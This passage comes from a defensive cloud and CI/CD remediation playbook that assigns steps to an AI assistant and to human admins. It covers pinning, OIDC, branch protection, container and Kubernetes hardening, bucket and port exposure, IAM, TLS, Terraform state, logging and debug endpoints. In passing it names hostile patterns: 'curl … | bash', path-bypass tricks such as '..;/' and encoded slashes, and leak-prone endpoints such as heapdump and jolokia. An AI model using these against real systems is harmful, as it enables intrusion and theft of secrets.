  2. `[Claude]` Pin container images (`FROM`, `image:`, `container:`, `services:`) by `@sha256:` digest (`docker buildx imagetools inspect <IMAGE>:<TAG>`); CircleCI orbs to an exact version; GitLab `include:` to a commit SHA; Terraform modules to a commit or exact version and commit `.terraform.lock.hcl`. Never invent a commit SHA or digest or write one from memory: look it up (`gh api repos/<OWNER>/<REPO>/commits/<TAG> --jq .sha`, `docker buildx imagetools inspect`). Offline, leave the finding `open` with an expected-failure test naming the finding and give the developer the lookup command (`fix_pending` only when another part of the same finding was fixed).
  3. `[Claude]` Replace `curl … | bash` with: download a specific version, verify a checksum or signature published by the vendor, then run. Or use the package manager or an official pinned image.
  4. `[Claude]` Enable automated updates for pins (Dependabot `github-actions` and `docker` ecosystems, or Renovate) so pins move forward by reviewed PR.
  5. `[You: org admin]` Optionally restrict allowed actions to an allowlist and require SHA pinning by policy (GitHub: Settings → Actions → General → "Require actions to be pinned to a full-length commit SHA").
- **Fixes that look right but aren't**: pinning to a tag (`@v4.1.2`: tags can be moved); pinning to a SHA that only exists in a fork; pinning once and never updating (you freeze known bugs in); pinning top-level actions while they call unpinned ones internally (prefer actions that pin their own dependencies); `curl` with `-fsSL` and HTTPS but no checksum.
- **Roll out without breaking production**: pinning the SHA the tag points to today changes nothing at runtime. Merge the pin PR alone, then let update PRs come one at a time.
- **Was it exploited?**: check advisories for each action/orb/image you used (GitHub Advisory Database, vendor posts) against the dates of your runs; if a compromised version ran, rotate every secret that job could read and inspect its logs.
- **Prove it**: `rg -n 'uses: [^#]+@(v?\d|main|master)' --hidden .github` returns nothing; `zizmor` unpinned-uses clean; image references contain `@sha256:`. Record the grep output.
- **If you can't fix it now**: remove secrets from jobs that use unpinned code; fork/vendor the action internally. `deferred`.
- **Effort / risk of breakage**: S / S.

### 13. Over-privileged CI token and long-lived cloud keys in CI → OIDC
- **In plain words**: the build system holds a permanent, powerful cloud password. Whoever gets into a build (a bad dependency, a PR trick, a leaked log) can take it away and use it for months. Short-lived, narrowly scoped logins remove the thing worth stealing.
- **Fix** (secure workflow and trust-policy conditions: supply-chain-and-cicd.md §7.5–7.6, §8):
  1. `[Claude]` Add `permissions: contents: read` at workflow top level and grant extra scopes per job only where needed.
  2. `[You: cloud IAM admin]` Create the federation trust. AWS: an IAM OIDC provider for `token.actions.githubusercontent.com` (or your GitLab URL) and a role whose trust policy pins `aud` and an exact `sub` (repo + branch or environment). GCP: Workload Identity Pool + provider with an attribute condition on the repository, then `roles/iam.workloadIdentityUser` on the service account. Azure: federated credential on the app registration / managed identity with the exact subject (`az ad app federated-credential create`).
     **Organisation or repository name unknown?** Don't guess and don't fall back to `*`: `[Claude]` makes it a required variable without a default and with a validation (in Terraform a `variable` with a `validation` block that refuses an empty value and `*`), so that `plan` stops until somebody fills it in; the value goes on the human list.
  3. `[You: cloud IAM admin]` Give that role only what the pipeline does (playbook 19); do not reuse the old user's admin policy. If the role exists already, its unused rights are part of this finding: list them and remove them here.
  4. `[Claude]` Switch the workflow: `permissions: id-token: write` on the deploy job plus `aws-actions/configure-aws-credentials` (`role-to-assume`), `google-github-actions/auth` (`workload_identity_provider`), or `azure/login` (client/tenant/subscription IDs, no secret). GitLab: `id_tokens:`. Pin these actions (playbook 12).
  5. `[You]` Remove the static keys from CI secrets, then deactivate and delete them at the provider (playbook 1 step 6).
- **Fixes that look right but aren't**: OIDC with a wildcard subject (`repo:<ORG>/*`: any repo or branch can assume the role); rotating the static key on a schedule but keeping it; `permissions: write-all` "to make it work"; `id-token: write` at workflow level for every job; keeping the old key in secrets "as backup".
- **Roll out without breaking production**: create the role alongside the keys → switch one non-production workflow → switch production deploy → confirm the old key is idle (`aws iam get-access-key-last-used`) → set it Inactive for a week → delete. A first deploy with a tighter role often fails on a missing permission: read the AccessDenied message, add that one action, repeat.
- **Was it exploited?**: cloud audit logs for the old key from IPs that are not your CI provider's ranges; actions the pipeline never performs (IAM changes, new compute, reads of unrelated buckets).
- **Prove it**: a workflow on a non-allowed branch (or a fork PR) fails to assume the role; the deploy from the allowed branch succeeds; no long-lived cloud keys in `gh secret list`; the old key no longer exists. Record role ARN/ID and the two run URLs.
- **If you can't fix it now**: scope the static key down, store it only in a protected environment, rotate now and set a 90-day rotation. `deferred` with `due`.
- **Effort / risk of breakage**: M / M.

### 14. Missing branch protection / required reviews
- **In plain words**: one person, or one stolen account or token, can put code straight into production with nobody looking. That includes changing the build pipeline itself.
- **Fix** (what to require: supply-chain-and-cicd.md §9):
  1. `[You: repo admin]` GitHub: Settings → Rules → Rulesets (or Branches → branch protection) on the default and release branches: require a pull request with at least 1 approval, dismiss stale approvals, require status checks, block force pushes and deletion, include administrators. GitLab: Settings → Repository → Protected branches (no direct push, no force push) and Merge request approvals (prevent author approval).
  2. `[Claude]` Add `CODEOWNERS` covering `.github/workflows/`, CI files, Dockerfiles, IaC and lockfiles; `[You]` enable "require review from code owners".
  3. `[You: repo admin]` Protect release tags and deployment environments (required reviewers).
  4. `[Claude]` If the team manages repo settings as code (Terraform `github_repository_ruleset`, GitLab provider), make the change there instead.
- **Fixes that look right but aren't**: protection that exempts admins or the CI bot that holds a write token; requiring reviews but allowing self-approval; protecting `main` while deploys run from an unprotected tag or branch; required checks that anyone can edit in the same PR without owner review.
- **Roll out without breaking production**: find automation that pushes directly (release bots, version bumpers, docs generators: `git log --format='%an' <BRANCH> | sort | uniq -c`), move them to PRs or add a narrow bypass. Solo maintainer: require status checks and block force pushes even if a second reviewer is not available, and say so in the report.
- **Was it exploited?**: commits on the default branch that did not come through a PR; force-push and protection-change events in the audit log; unexpected changes to workflow files.
- **Prove it**: `gh api repos/<OWNER>/<REPO>/rulesets` (or `…/branches/<BRANCH>/protection`) shows the rules; a direct `git push` of a test commit to the default branch is rejected. Record the API output (it contains no secrets).
- **If you can't fix it now**: plan limits (some features need a paid tier on private repos: verify) → alert on direct pushes, require signed tags for releases. `deferred` or `accepted_risk` with a named approver.
- **Effort / risk of breakage**: S / S.

---

## Containers and Kubernetes

### 15. Dockerfile: root user, unpinned/EOL base, bloated image
- **In plain words**: the app runs as the all-powerful user inside its container, on a base image that changes under you or is out of support, with compilers and shells an attacker can use. A bug in the app then becomes control of the container and an easier path to the host.
- **Fix** (target Dockerfile: iac-cloud-containers.md §2):
  1. `[Claude]` Multi-stage build: build tools in the first stage, copy only the built app into a slim or distroless runtime stage.
  2. `[Claude]` Create and switch to a non-root user with a numeric ID (`USER 10001:10001`); `COPY --chown` what the app must write; listen on a port ≥ 1024 (e.g. 8080) and map 80/443 outside.
  3. `[Claude]` Use a supported base and pin it by digest (playbook 12 step 2, playbook 7); remove `ADD <URL>`, package caches, and debugging tools.
  4. `[Claude]` Add `.dockerignore`; add `hadolint` and `trivy image` to CI.
- **Fixes that look right but aren't**: `USER root` again later in the file for convenience; `chmod -R 777` to make non-root work; `latest`; `apt-get upgrade` instead of a newer base; running as non-root in the Dockerfile while Kubernetes/compose overrides it with `privileged` or `user: 0`.
- **Roll out without breaking production**: non-root breaks on file permissions, low ports and writable paths. Test locally with `docker run --read-only --user 10001 --cap-drop ALL <IMAGE>`, add a `tmpfs`/volume only for the paths that fail, check volume ownership in the cluster (`fsGroup`), then canary.
- **Was it exploited?**: not a leak by itself. Look only if there is another finding that gives code execution.
- **Prove it**: `docker inspect --format '{{.Config.User}}' <IMAGE>` is non-empty and not `0`/`root`; `docker run --rm <IMAGE> id` shows a non-zero uid; hadolint and trivy output; image size before/after. Record them.
- **If you can't fix it now**: enforce non-root and dropped capabilities from the orchestrator side (`securityContext`), read-only root filesystem. `mitigated` or `deferred`.
- **Effort / risk of breakage**: S–M / M.

### 16. Kubernetes: privileged pods, hostPath/host namespaces, cluster-admin, tokens, NetworkPolicy, secrets, limits
- **In plain words**: a pod has been given the keys to the machine it runs on, or to the whole cluster, or can talk to everything. One compromised app then means every app and every secret in the cluster. Passwords sitting in YAML or Helm values are readable by anyone with the repo. Without limits, one misbehaving pod can starve the rest.
- **Fix** (field-level targets and snippets: iac-cloud-containers.md §3.1–3.5):
  1. `[Claude]` Pod security: remove `privileged`, `hostNetwork`/`hostPID`/`hostIPC`, `hostPath` (especially the container runtime socket); set `runAsNonRoot`, `allowPrivilegeEscalation: false`, `capabilities.drop: [ALL]`, `seccompProfile: RuntimeDefault`, `readOnlyRootFilesystem: true`. Before the last one, search the code for files it writes (temporary files, uploads, caches, logs, a local database) and mount an `emptyDir` or a volume at exactly those paths; otherwise the pod fails at the first write, not at start-up.
  2. `[Claude]` RBAC: replace `cluster-admin` and `*` verbs/resources with a namespaced `Role` listing the exact resources and verbs; one ServiceAccount per workload.
  3. `[Claude]` Tokens: `automountServiceAccountToken: false` on pods that never call the Kubernetes API.
  4. `[Claude]` Network: a default-deny `NetworkPolicy` per namespace plus explicit allows (remember DNS egress). A Service of `type: LoadBalancer` or `NodePort` on a workload that should only be reached inside the cluster is a finding here too, because it goes round the gateway: use `ClusterIP` and let only the ingress or gateway be public.
  5. `[Claude]` Secrets: move values out of manifests and `values.yaml` into External Secrets / Secrets Store CSI / Sealed Secrets / SOPS (secrets-management.md §6). `[You]` rotate any secret that was committed (playbook 1); base64 in a `Secret` manifest is not encryption.
  6. `[Claude]` Resources: set CPU/memory `requests` and a memory `limit` for every container; add `LimitRange`/`ResourceQuota` per namespace.
  7. `[You: cluster admin]` Apply the manifests; label namespaces for Pod Security Admission; confirm the CNI plugin actually enforces NetworkPolicy *(without a plugin that implements it, a NetworkPolicy has no effect)*; enable encryption of Secrets at rest.
  8. `[Claude]` writes the list, `[You: cluster admin]` runs it once the new objects work: **delete what was removed.** `kubectl apply` does not delete: a Role, RoleBinding, Service or Secret that you took out of the files, or renamed, **stays active in the cluster**. One line per object: `kubectl delete <KIND> <NAME> -n <NS>`. (Helm, Argo CD and Flux remove it only if they manage the object and pruning is on; check.) This is a closing step: until then the old right or the old public address still exists.
- **Fixes that look right but aren't**: dropping `privileged` but adding `SYS_ADMIN`; a `RoleBinding` to the `cluster-admin` ClusterRole "just in this namespace" for a workload that can then create privileged pods; a NetworkPolicy on a CNI that ignores it; `kubectl create secret` from a file that is also in git; limits copied from a blog instead of measured; a broad binding deleted from the file but not from the cluster.
- **Roll out without breaking production**:
  - Pod security: label the namespace `pod-security.kubernetes.io/warn=restricted` and `audit=restricted` first; `kubectl label --dry-run=server --overwrite ns <NS> pod-security.kubernetes.io/enforce=restricted` lists the pods that would be rejected. Fix them, then enforce.
  - RBAC: find what the account really uses from API server audit logs; create the narrow Role and binding, switch the workload, then delete the broad binding.
  - NetworkPolicy: map real traffic first (CNI flow logs such as Hubble or Calico, service mesh telemetry); apply allows before the default deny; one namespace at a time, non-production first.
  - Limits: derive from observed usage (`kubectl top pod`, metrics over a week) plus headroom; a memory limit set too low gets the pod killed (OOMKilled).
- **Was it exploited?**: API server audit logs for the service account (secret reads, pod exec, new RoleBindings, pods created with host mounts); unknown pods, DaemonSets or images; node-level alerts. Signs of a container escape or cluster-admin misuse → stop and escalate.
- **Prove it**: `kubectl auth can-i --list --as=system:serviceaccount:<NS>:<SA>` shows only the intended verbs; `kubectl auth can-i create pods --as=…` is `no`; the server-side dry run reports no violations; from a test pod, `curl` to a service in another namespace times out; `kubectl get <KIND> <NAME> -n <NS>` for every removed object answers `NotFound`, and `kubectl get svc -A` shows no unexpected `LoadBalancer` or `NodePort`; `kubectl get pod <POD> -o jsonpath='{.spec.containers[*].securityContext}'`; `kubescape`/`trivy config`/`checkov` re-scan. Record the outputs.
- **If you can't fix it now**: a workload that truly needs host access (CNI, storage, monitoring agents) goes in its own namespace and nodes with a documented exception; everything else gets PSA `baseline` now. `mitigated` or `deferred`; vendor charts you cannot change → `no_fix_available` with the isolation as the control.
- **Effort / risk of breakage**: M–L / M–L (NetworkPolicy and RBAC tightening are the risky parts).

---

## Cloud

### 17. Public object storage (S3 / GCS / Azure Blob) holding private data
- **In plain words**: a storage bucket with private files can be read (or listed, or written) by anyone on the internet who guesses or finds its address. Bots scan for these constantly.
- **Fix** (IaC fields: iac-cloud-containers.md §4–6):
  1. `[Claude]` Find out why it is public and who relies on it: grep code, frontends and docs for the bucket URL; classify the contents (user uploads, backups, logs, static site assets).
  2. `[Claude]` Change the IaC: AWS all four `aws_s3_bucket_public_access_block` flags true and no `Principal: "*"` in the bucket policy; GCS no `allUsers`/`allAuthenticatedUsers` bindings, uniform bucket-level access and public access prevention; Azure `allow_nested_items_to_be_public = false`.
  3. `[Claude]` Replace public reads in the app with short-lived signed URLs (S3 presigned, GCS signed URL, Azure SAS with short expiry) or serve through the CDN with origin access control (CloudFront OAC and equivalents).
  4. `[You: cloud admin]` Apply. If IaC is not used: AWS `aws s3api put-public-access-block --bucket <BUCKET> --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true`; GCP `gcloud storage buckets update gs://<BUCKET> --public-access-prevention` and remove the `allUsers` binding; Azure `az storage account update -n <ACCOUNT> -g <RG> --allow-blob-public-access false`. Then turn on the account/org-level block so new buckets start private.
  5. `[You]` Secrets or keys found inside the bucket → rotate (playbook 1).
- **Fixes that look right but aren't**: an unguessable bucket or object name; turning off listing only (known URLs still work); removing the policy but leaving public object ACLs; `allAuthenticatedUsers` (that is any Google account); a SAS token valid for years; a public bucket "only temporarily".
- **Roll out without breaking production**: blocking public access breaks every legitimate anonymous reader at once. Turn on access logging (S3 server access logs or CloudTrail data events, GCS data access logs, Azure storage logs) and review a few days of anonymous requests; ship signed URLs/CDN first; then block. If the data is clearly sensitive, block now and fix the readers after.
- **Was it exploited?**: bucket access logs for anonymous GET/LIST from unknown IPs, large egress in billing, unexpected new or modified objects if it was writable. If logging was off you cannot rule it out: say so. Personal or regulated data exposed → breach assessment by a human (see end).
- **Prove it**: from outside any company network, `curl -I https://<BUCKET_URL>/<KNOWN_OBJECT>` is refused and listing is refused (S3: 403; Azure Blob: 404 or 409 for a private container; GCS: 401/403); `aws s3api get-public-access-block`; IAM Access Analyzer shows no public finding for the bucket; a signed URL works and expires. Record the outputs.
- **If you can't fix it now**: move the sensitive objects to a private bucket today; leave only truly public assets. `mitigated`.
- **Effort / risk of breakage**: S / M.

### 18. Database or admin port open to the internet
- **In plain words**: your database (or SSH, RDP, Redis, Elasticsearch, an admin panel) answers to the whole internet. Attackers try stolen and default passwords against it around the clock and use any new flaw the day it is published.
- **Fix**:
  1. `[Claude]` In IaC, remove `0.0.0.0/0` and `::/0` from ingress on admin and data ports (list: iac-cloud-containers.md §4); allow only the app's security group / subnet; set the database to private (`publicly_accessible = false`, GCP private IP, Azure private endpoint and public network access disabled). Look at the **client's outgoing rules** too: if the app's group limits egress, it needs a rule to the database port, or the fix cuts the app off; if its egress is open to everything, narrow it. Two security groups that name each other cannot both use inline rules in Terraform (the plan reports a cycle): use separate rule resources (`aws_vpc_security_group_ingress_rule`, `aws_vpc_security_group_egress_rule`), and do not mix inline and separate rules for one group.
  2. `[Claude]` Require TLS for database connections on both sides: server parameter (PostgreSQL on RDS `rds.force_ssl=1`, MySQL `require_secure_transport=ON`, Azure "enforce SSL") and client connection string with certificate verification (`sslmode=verify-full` or the driver's equivalent).
  3. `[You: cloud/network admin]` Give humans a private way in instead of an open port: AWS SSM Session Manager (including port forwarding to RDS), GCP IAP TCP forwarding (`gcloud compute start-iap-tunnel`) or Cloud SQL Auth Proxy, Azure Bastion, or a VPN.
  4. `[You: cloud/network admin]` Apply; where no IaC: `aws ec2 revoke-security-group-ingress …`, `aws rds modify-db-instance --no-publicly-accessible`, `gcloud compute firewall-rules update`, `az network nsg rule update`.
  5. `[You: DB admin]` If it was exposed with password auth: change the passwords, remove unknown users, patch the engine.
- **Fixes that look right but aren't**: moving to a non-standard port; allowlisting a home or office IP that later changes hands; a strong password as the only control; a "temporary" open rule (nobody removes it; if unavoidable give it an expiry and a ticket); fail2ban only; closing IPv4 but not IPv6.
- **Roll out without breaking production**: find who connects from outside before closing: VPC flow logs for the port, DB connection logs (`pg_stat_activity`, MySQL processlist, audit logs), then ask about BI tools, partners, developer laptops and migrations in CI. Add the private path, move each client, narrow the rule to known IPs for a few days, then remove it.
- **Was it exploited?**: DB auth logs for failed-then-successful logins from unknown IPs; new DB users, dropped tables, ransom notes in tables; unusual egress; for SSH/RDP, auth logs and new accounts or keys. Any successful unknown login → stop and escalate.
- **Prove it**: from an outside network the developer controls, `nc -vz <HOST> <PORT>` times out; `aws ec2 describe-security-groups` shows no world-open rule on the port; a non-TLS client connection is refused (`psql "sslmode=disable …"` fails). Record them.
- **If you can't fix it now**: restrict to specific source IPs, enforce TLS and strong unique credentials, enable DB audit logging and alerts on failed logins. `mitigated`.
- **Effort / risk of breakage**: M / M.

### 19. Over-broad IAM (wildcards, Owner/Editor/Contributor) → least privilege
- **In plain words**: an app, pipeline or person has permission to do almost anything in the cloud account. If that one identity is compromised, the attacker gets everything, including the ability to create more access for themselves.
- **Fix** (escalation paths to remove first: iac-cloud-containers.md §4.1):
  1. `[Claude]` From code and IaC, list what the identity actually does: which services, which actions, which resources.
  2. `[You: IAM read access]` Get real usage data. AWS: IAM Access Analyzer policy generation from CloudTrail, or `aws iam generate-service-last-accessed-details --arn <ROLE_ARN>` then `get-service-last-accessed-details`. GCP: IAM recommender (`gcloud recommender recommendations list --recommender=google.iam.policy.Recommender --location=global --project=<PROJECT>`). Azure: Activity Log by caller; Entra access reviews (need Microsoft Entra ID Governance or Entra Suite licences; some capabilities work with Entra ID P2).
  3. `[Claude]` Write the narrow policy in IaC: named actions (no `*`), specific resource ARNs/IDs, conditions where useful; predefined narrow roles instead of Owner/Editor/Contributor; split human admin from workload identities. Remove privilege-escalation permissions first (`iam:PassRole` on `*`, policy edit rights, role-assignment write).
  4. `[Claude]` `aws accessanalyzer validate-policy` / `terraform plan` to check syntax and findings.
  5. `[You: IAM admin]` Apply in stages (below).
- **Fixes that look right but aren't**: swapping `*` for `s3:*` on `*`; adding a Deny for the scary actions while keeping Allow `*`; a new narrow role while the old admin role stays attached; trimming based on a few days of logs (monthly and yearly jobs break); granting at the organization/subscription/project level when one resource was meant.
- **Roll out without breaking production**: attach the new narrow policy alongside the old → non-production first → observe at least one full business cycle → in production, remove the broad policy while watching for AccessDenied in CloudTrail / Activity Log / audit logs → keep the old policy document (detached) for fast rollback for two weeks → delete. AWS permissions boundaries or GCP deny policies can cap risk in the meantime.
- **Was it exploited?**: audit logs for the identity: IAM changes, new keys/users/roles, calls from unfamiliar IPs or regions, services it never normally uses. If the identity also had a leaked key, playbook 1.
- **Prove it**: `aws iam simulate-principal-policy --policy-source-arn <ROLE_ARN> --action-names iam:CreateUser s3:DeleteBucket` returns implicitDeny while the needed actions return allowed; GCP Policy Troubleshooter / `gcloud projects get-iam-policy` shows no basic roles for the principal; `az role assignment list --assignee <ID>` shows scoped roles only; app smoke test passes. Record outputs.
- **If you can't fix it now**: remove the escalation permissions and unused services today, add a boundary, alert on IAM changes by this identity. `deferred` with `due` for the rest.
- **Effort / risk of breakage**: L / L.

### 20. Unauthenticated function URLs / API gateways
- **In plain words**: a cloud function or API route can be called by anyone on the internet with no login. Whatever it does (read data, send email, spend money) anyone can trigger, as often as they like.
- **Fix** (IaC fields: iac-cloud-containers.md §7):
  1. `[Claude]` Decide per endpoint who should call it: your users (JWT/OIDC authorizer), another service (cloud IAM auth), a third party's webhook (signature verification in code), or genuinely public.
  2. `[Claude]` Set it in IaC. AWS Lambda URL `authorization_type = "AWS_IAM"` and remove the `Principal: "*"` invoke permission; API Gateway route `authorization` set to an IAM, JWT, Cognito or Lambda authorizer. GCP Cloud Run / Functions: remove `allUsers` from `roles/run.invoker`. Azure Functions: `authLevel` not `anonymous`, plus App Service Authentication.
  3. `[Claude]` Webhooks that must be public: verify the provider's signature with a constant-time compare, enforce a timestamp window, add rate limits and a body size cap.
  4. `[You: cloud admin]` Apply. No IaC: `aws lambda update-function-url-config --function-name <FN> --auth-type AWS_IAM`; `gcloud run services remove-iam-policy-binding <SVC> --member=allUsers --role=roles/run.invoker`.
- **Fixes that look right but aren't**: a secret path or query-string key; checking a custom header anyone can send; CORS (it limits browsers, not attackers); an API key in the mobile app or frontend bundle; auth in the gateway while the function URL stays directly reachable.
- **Roll out without breaking production**: list callers from function/gateway access logs (source, user agent, volume). Update each caller to send credentials first; where the platform allows, accept both for a short period at the app layer, then enforce.
- **Was it exploited?**: invocation counts and billing spikes, access logs from unknown IPs, side effects (emails sent, records created), downstream data reads by the function's role.
- **Splitting a shared role (Serverless Framework)**: give each function its own role: built in to current Serverless Framework (`provider.iam.role.mode: perFunction`, or function-level `iam.role.statements`), or a per-function `role:` that points at an IAM role you define under `resources`, or on older versions the `serverless-iam-roles-per-function` plugin; move each statement to the one function that needs it, with real resource ARNs. If one function's needs are unknown (its code is elsewhere), leave only that function on a separate, clearly named broad role and track it as the remainder of the finding with a review date.
- **Note (AWS Lambda function URLs with IAM auth)**: callers need both `lambda:InvokeFunctionUrl` and `lambda:InvokeFunction` (both are required for function URLs created from October 2025); grant both to the specific caller principal only, and in a resource-based policy put the `lambda:InvokedViaFunctionUrl` condition on the `InvokeFunction` statement. In Serverless Framework/SAM the setting is on the function's `url`/`FunctionUrlConfig` (`authorizer: aws_iam` / `AuthType: AWS_IAM`); a role shared by several functions must be split so each function gets only its own statements.
- **Prove it**: `curl -i https://<ENDPOINT>` with no credentials returns 401/403; the signed or authenticated call succeeds; webhook with a wrong signature is rejected (test). Record the status codes.
- **If you can't fix it now**: rate limit and a WAF/IP allowlist in front, reduce the function role's permissions, alert on invocation spikes. `mitigated`.
- **Effort / risk of breakage**: S–M / M.

### 21. Missing encryption at rest / in transit, old TLS versions
- **In plain words**: data is stored or sent in a form that can be read by someone who gets the disk, a backup or snapshot, or a position on the network. Old TLS versions have known breaks and fail compliance checks.
- **Fix** (fields: iac-cloud-containers.md §3.6, §4–6):
  1. `[Claude]` At rest, in IaC: enable storage/database/volume encryption, default encryption for new volumes (`aws_ebs_encryption_by_default`), key rotation on customer-managed keys, encrypted backups and snapshots.
  2. `[You: cloud admin, maintenance window]` Existing unencrypted databases usually cannot be switched in place. RDS: snapshot → copy the snapshot with encryption → restore → cut over. Plan the same pattern for unencrypted volumes. *(Other providers and engines: verify; many already encrypt by default.)*
  3. `[Claude]` In transit: redirect HTTP to HTTPS, HSTS, minimum TLS 1.2 (prefer 1.3) on load balancers, CDNs, ingress, storage accounts and app servers; TLS with certificate verification on service-to-database and service-to-service calls; deny non-TLS access in bucket policy (`aws:SecureTransport`).
  4. `[You: cloud admin]` Apply the TLS policy (ALB/CloudFront security policy name, Azure `--min-tls-version`, GCP SSL policy: verify current recommended names).
- **Fixes that look right but aren't**: encrypting the disk and calling data "encrypted" against an attacker who has app or API access (it only protects against stolen media and snapshots); TLS at the edge and plain text inside across shared networks; turning off certificate verification to make TLS "work"; a self-signed cert with verification disabled; application-level base64.
- **Roll out without breaking production**: for TLS, check which protocol versions clients use before raising the floor (load balancer/CDN access logs record protocol and cipher); notify owners of old clients; change one listener, watch handshake errors, continue. For the encrypted DB migration: rehearse in staging, measure restore time, cut over with replication or a short write freeze, keep the old instance stopped until verified.
- **Was it exploited?**: rarely visible. Check whether unencrypted snapshots, AMIs or backups were shared or public (iac-cloud-containers.md §4 "Public AMI / snapshot").
- **Prove it**: `openssl s_client -connect <HOST>:443 -tls1_1` fails and `-tls1_2` succeeds (or `testssl.sh`/`sslyze` on an owned host); `curl -sI http://<HOST>` redirects; provider `describe` output shows `Encrypted: true` / `StorageEncrypted: true`; `checkov`/`trivy config` re-scan. Record them.
- **If you can't fix it now**: restrict snapshot sharing, tighten network access to the store, schedule the migration. `deferred` with `due`.
- **Effort / risk of breakage**: S / M for TLS and new resources; L / M for migrating an existing database.

### 22. Exposed Terraform state / tfvars
- **In plain words**: Terraform's state file is a full inventory of your cloud, and it stores database passwords, keys and tokens in plain text. If it is in git, in a public bucket or in a CI artifact, a reader gets all of them at once.
- **Fix**:
  1. `[Claude]` List which secrets are in the state or tfvars by resource type and attribute name only (never print values): `rg -n '"(password|secret|private_key|token|access_key)[a-z_]*"' <STATE_FILE> --only-matching | sort | uniq -c`.
  2. `[You]` Rotate every one of them (playbook 1). Marking a variable `sensitive` hides it from output, not from state.
  3. `[Claude]` Configure a remote backend with encryption, locking, versioning and no public access (S3 with `encrypt = true` and state locking, GCS, `azurerm`, or HCP Terraform); `git rm --cached` state and tfvars; add `*.tfstate*`, `*.tfvars`, `.terraform/` to `.gitignore` (secrets-management.md §7); keep an `example.tfvars` with placeholders.
  4. `[You: cloud admin]` Create the backend bucket/container with access limited to the pipeline role and a few admins, then `terraform init -migrate-state`.
  5. `[Claude]` Stop new secrets entering state where the provider allows: generate them in the secret manager and reference by ARN/ID, or use ephemeral/write-only arguments in recent Terraform/OpenTofu *(version support: verify)*. Don't upload plan files or state as CI artifacts.
- **Fixes that look right but aren't**: deleting the state file from git in a new commit without rotating; `.gitignore` after the fact; `sensitive = true` as protection; encrypting the bucket but leaving read access to every engineer and CI job; storing state in the same public bucket as website assets.
- **Roll out without breaking production**: back up the state first (`terraform state pull > <BACKUP_OUTSIDE_REPO>`), migrate, run `terraform plan` and expect no changes, and only then delete local copies. Make sure nobody applies during the migration.
- **Was it exploited?**: bucket/object access logs for the state object; git host traffic and clone data if it was in a public repo; then per-secret usage logs (playbook 1). A cloud-admin credential in exposed state → stop and escalate.
- **Prove it**: `git ls-files | rg 'tfstate|\.tfvars$'` is empty (except the example); anonymous `curl -I` to the state object returns 403; `terraform plan` shows no drift after migration; rotation dates per secret. Record them.
- **If you can't fix it now**: make the location private immediately and rotate the highest-value secrets first. Status `open` / `action_owner: "user"`.
- **Effort / risk of breakage**: M / M.

### 23. Missing audit logging and alerting
- **In plain words**: nothing is recording who did what in your cloud account, or nobody is told when something alarming happens. If you are attacked you will not notice, and afterwards you cannot tell what was taken. Every "Was it exploited?" step in this file depends on these logs.
- **Fix** (IaC fields: iac-cloud-containers.md §4 "CloudTrail gaps", §5, §6):
  1. `[Claude]` In IaC: AWS a multi-region CloudTrail with log file validation, delivered to a dedicated bucket that app roles cannot write or delete; GCP Data Access audit logs for sensitive services (Admin Activity is always on) and a log sink to a locked bucket; Azure a subscription diagnostic setting exporting the Activity Log to Log Analytics or storage, plus resource diagnostic settings for Key Vault, storage and databases.
  2. `[Claude]` Add logs for the sensitive stores: S3/GCS data events on buckets with private data, database audit logs, load balancer and VPC flow logs, Kubernetes API audit logs.
  3. `[You: cloud admin]` Apply; turn on managed threat detection (GuardDuty, Security Command Center, Defender for Cloud: tiers and cost, verify).
  4. `[You: cloud admin]` Create a small set of alerts that go to people, not a mailbox nobody reads: root/break-glass login, IAM policy or role-assignment changes, new access keys, logging disabled or trail deleted, security group opened to the world, bucket made public, billing budget threshold.
  5. `[You]` Set retention to match your obligations (commonly 12 months for PCI DSS; confirm yours) and restrict who can read the logs.
- **Fixes that look right but aren't**: logs stored in the same account and bucket the attacker would control, with delete rights; a trail in one region only; logging everything with no alert; alerts to a shared inbox; application logs that contain secrets or personal data (web-frontend-and-middleware.md covers log hygiene).
- **Roll out without breaking production**: enabling logs does not affect workloads; the risk is cost. Data-event and flow logs can be large: start with the sensitive buckets and set lifecycle rules. Tune alerts for a week before paging anyone.
- **Was it exploited?**: unknowable for the period without logs; say so in the report. Check whether logging was *turned off* by someone (`StopLogging`, `DeleteTrail`, sink deletion): that is an attacker move and a reason to escalate.
- **Prove it**: `aws cloudtrail get-trail-status --name <TRAIL>` shows `IsLogging: true` and `describe-trails` shows multi-region; `gcloud logging sinks list`; `az monitor diagnostic-settings subscription list`; trigger one harmless alert (create and delete a test security group rule) and confirm it arrives. Record outputs and the alert screenshot reference.
- **If you can't fix it now**: enable the free baseline today (management-event trail, Activity Log export) and a billing alert. `deferred` for the rest.
- **Effort / risk of breakage**: S / S (cost risk M).

### 24. Debug/admin/actuator endpoints exposed at the edge
- **In plain words**: pages meant for developers and operators (debug consoles, Spring Actuator, profilers, metrics, API docs, admin dashboards) are reachable from the internet. They hand out configuration, memory contents and sometimes a way to run commands.
- **Fix**:
  1. `[Claude]` Inventory them: Spring `/actuator/*` (`env`, `heapdump`, `loggers`, `jolokia`), Go `/debug/pprof`, Django/Flask/Laravel/Rails debug mode and debug toolbars, `phpinfo`, `/metrics`, Swagger/GraphiQL in production, queue and DB admin UIs, Kubernetes dashboard, Kibana/Grafana/Prometheus.
  2. `[Claude]` Turn off in production config what production does not need (debug flags off; Spring `management.endpoints.web.exposure.include=health,info`); put the rest on a separate internal-only port or listener (`management.server.port`, bind to localhost or the cluster network) and require authentication on it.
  3. `[Claude]` Deny the paths at the ingress/load balancer/CDN as a second layer, and make sure `health` shows no details to anonymous callers.
  4. `[You: edge/cloud admin]` Apply edge rules; reach admin tools through SSO, VPN or an identity-aware proxy rather than a public URL.
  5. `[You]` If `env`, `heapdump`, a debug console or a config page was public, treat every secret in that process as leaked and rotate (playbook 1).
- **Fixes that look right but aren't**: a WAF or path rule only, with the endpoint still enabled (path tricks such as `..;/`, encoded slashes or a second hostname get around it); basic auth with a shared password; hiding the link; a `robots.txt` entry; relying on the framework masking values in `/env` while `/heapdump` is open.
- **Roll out without breaking production**: find what scrapes these today (Prometheus, uptime checks, load balancer health checks, deployment tooling) and move them to the internal port first, or health checks fail and instances get recycled.
- **Was it exploited?**: access logs for the paths from external IPs, especially large responses (`heapdump`) and POSTs to `env`, `loggers`, `jolokia`, `shutdown`; then usage logs for any secret that was exposed.
- **Prove it**: from outside, `curl -i https://<HOST>/actuator/env` (and each inventoried path, plus an encoded variant) returns 401/403/404; internal scrape still works; production config has debug off (test). Record status codes.
